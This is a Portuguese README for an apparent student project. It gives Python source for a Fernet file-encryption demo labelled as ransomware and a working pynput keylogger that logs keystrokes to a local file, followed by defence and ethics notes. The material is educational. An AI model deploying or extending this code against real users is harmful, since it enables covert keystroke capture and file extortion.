# ProjetoKeyLogger-Ransomware
Documentação referente ao projeto - KeyLogger &amp;&amp; Ransomware


 

Atividade: Ransomware e Keylogger 

 

 

Introdução 

Este projeto tem como objetivo simular comportamentos de malware (Ransomware e Keylogger) em um ambiente controlado e seguro, utilizando Python. 

A proposta é compreender como essas ameaças funcionam e como podemos preveni-las, documentando todo o processo de forma ética e educacional. 

Estrutura do Projeto 

 

 

Ransomware Simulado 

Script que criptografa e descriptografa arquivos de teste, utilizando a biblioteca cryptography.fernet. Inclui geração de chave, salvamento seguro e função para restaurar os arquivos. 

Funcionalidades: 

- Geração de chave (Fernet.generate_key()) 

- Criptografia e descriptografia de arquivos 

 

  ############################################################################################################################


Código:  

  ############################################################################################################################


from cryptography.fernet import Fernet 

import os 

 

CHAVE_PATH = "chave.key" 

 

def gerar_chave() -> bytes: 

    """ 

    Gera uma chave Fernet e salva em disco. 

    Retorna a chave gerada. 

    """ 

    chave = Fernet.generate_key() 

    with open(CHAVE_PATH, "wb") as f: 

        f.write(chave) 

    return chave 

 

def carregar_chave() -> bytes: 

    """ 

    Carrega a chave do arquivo CHAVE_PATH. 

    """ 

    if not os.path.exists(CHAVE_PATH): 

        raise FileNotFoundError(f"Arquivo de chave não encontrado: {CHAVE_PATH}") 

    with open(CHAVE_PATH, "rb") as f: 

        return f.read() 

 

def criptografar_arquivo(caminho_arquivo: str, chave: bytes) -> None: 

    """ 

    Criptografa o conteúdo do arquivo usando Fernet. 

    """ 

    if not os.path.exists(caminho_arquivo): 

        raise FileNotFoundError(f"Arquivo não encontrado: {caminho_arquivo}") 

 

    f = Fernet(chave) 

    with open(caminho_arquivo, "rb") as file: 

        dados = file.read() 

 

    dados_encriptados = f.encrypt(dados) 

 

    # Escreve de volta (in-place) – em contexto educacional/teste 

    with open(caminho_arquivo, "wb") as file: 

        file.write(dados_encriptados) 

 

def descriptografar_arquivo(caminho_arquivo: str, chave: bytes) -> None: 

    """ 

    Descriptografa o conteúdo do arquivo usando Fernet. 

    """ 

    if not os.path.exists(caminho_arquivo): 

        raise FileNotFoundError(f"Arquivo não encontrado: {caminho_arquivo}") 

 

    f = Fernet(chave) 

    with open(caminho_arquivo, "rb") as file: 

        dados = file.read() 

 

    dados_decriptados = f.decrypt(dados) 

 

    with open(caminho_arquivo, "wb") as file: 

        file.write(dados_decriptados) 

 

def main(): 

    print("=== Demo educativa de criptografia Fernet ===") 

    caminho = input("Informe o caminho do arquivo de teste (ex.: test_files/exemplo.txt): ").strip() 

 

    if not os.path.isfile(caminho): 

        print("Arquivo inválido. Use um arquivo de teste.") 

        return 

 

    # Gera chave se não existir; caso exista, reaproveita 

    if os.path.exists(CHAVE_PATH): 

        chave = carregar_chave() 

    else: 

        chave = gerar_chave() 

 

    acao = input("Digite 'E' para criptografar ou 'D' para descriptografar: ").strip().upper() 

    confirmar = input(f"Tem certeza que deseja alterar o arquivo '{caminho}'? (sim/nao): ").strip().lower() 

 

    if confirmar != "sim": 

        print("Operação cancelada.") 

        return 

 

    try: 

        if acao == "E": 

            criptografar_arquivo(caminho, chave) 

            print("Arquivo criptografado com sucesso (demo).") 

        elif acao == "D": 

            descriptografar_arquivo(caminho, chave) 

            print("Arquivo descriptografado com sucesso (demo).") 

        else: 

            print("Ação inválida. Use 'E' ou 'D'.") 

    except Exception as e: 

        print(f"Erro: {e}") 

 

if __name__ == "__main__": 

    main() 



 ############################################################################################################################

 
**Foram feitas modificações no código para criptografar e descriptografar via terminal ao invés de rodar 2 códigos. 

 ############################################################################################################################

 


 

 

 

 

 

Keylogger Simulado 

Descrição: Script que captura teclas pressionadas e registra em arquivo .txt, ignorando teclas irrelevantes e tratando caracteres especiais. 

Funcionalidades: 

- Uso da biblioteca pynput 

- Registro em arquivo com codificação UTF-8 

 

 
 ############################################################################################################################

Código:  

 ############################################################################################################################
 

from pynput import keyboard 

import os 

 

# Caminho absoluto correto (use uma das formas indicadas) 

BASE_DIR = r"C:\Users\brenn\Downloads\Keylogger"  # raw string evita unicodeescape 

LOG_PATH = os.path.join(BASE_DIR, "log.txt") 

 

# Garante que a pasta existe 

os.makedirs(BASE_DIR, exist_ok=True) 

 

# Teclas para ignorar 

IGNORAR = { 

    keyboard.Key.shift, 

    keyboard.Key.shift_r, 

    keyboard.Key.ctrl, 

    keyboard.Key.ctrl_l, 

    keyboard.Key.ctrl_r, 

    keyboard.Key.alt, 

    keyboard.Key.alt_l, 

    keyboard.Key.cmd, 

    keyboard.Key.caps_lock, 

} 

 

def on_press(key): 

    try: 

        # Letras, símbolos e números 

        with open(LOG_PATH, "a", encoding="utf-8") as f: 

            f.write(key.char) 

    except AttributeError: 

        # Teclas especiais 

        if key in IGNORAR: 

            return 

        with open(LOG_PATH, "a", encoding="utf-8") as f: 

            if key == keyboard.Key.space: 

                f.write(" ") 

            elif key == keyboard.Key.enter: 

                f.write("\n") 

            elif key == keyboard.Key.tab: 

                f.write("\t") 

            elif key == keyboard.Key.backspace: 

                f.write("<BACKSPACE>") 

            elif key == keyboard.Key.esc: 

                f.write("<ESC>") 

                # return False  # opcional: encerrar pelo ESC 

            else: 

                nome = getattr(key, "name", None) 

                f.write(f"<{nome if nome else str(key)}>") 

 

def on_release(key): 

    # Encerrar ao pressionar ESC (opcional; mais comum aqui) 

    if key == keyboard.Key.esc: 

        return False 

 

if __name__ == "__main__": 

    print("Gravando em:", LOG_PATH) 

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener: 

        listener.join() 

  ############################################################################################################################
 
 ############################################################################################################################





Reflexão sobre Defesa 

Medidas para prevenção e mitigação: 

- Antivírus e EDR: Monitoramento de comportamento 

- Sandboxing: Execução segura de arquivos suspeitos 

- Firewall: Bloqueio de tráfego malicioso 

- Conscientização do usuário: Evitar abrir anexos desconhecidos 

- Backup offline: Reduz impacto de ransomware 

- Políticas de privilégio mínimo: Restringir execução de scripts 

 

 

Conclusão 

Com este projeto, compreendi como malwares simulados funcionam, os riscos que representam e a importância das camadas de defesa. A prática reforçou conceitos de criptografia, manipulação de arquivos e segurança ofensiva/defensiva. 

Observações Éticas 

Todo o projeto foi realizado em ambiente controlado, com fins educacionais, sem impacto real. O objetivo é demonstrar entendimento e reforçar práticas seguras. 
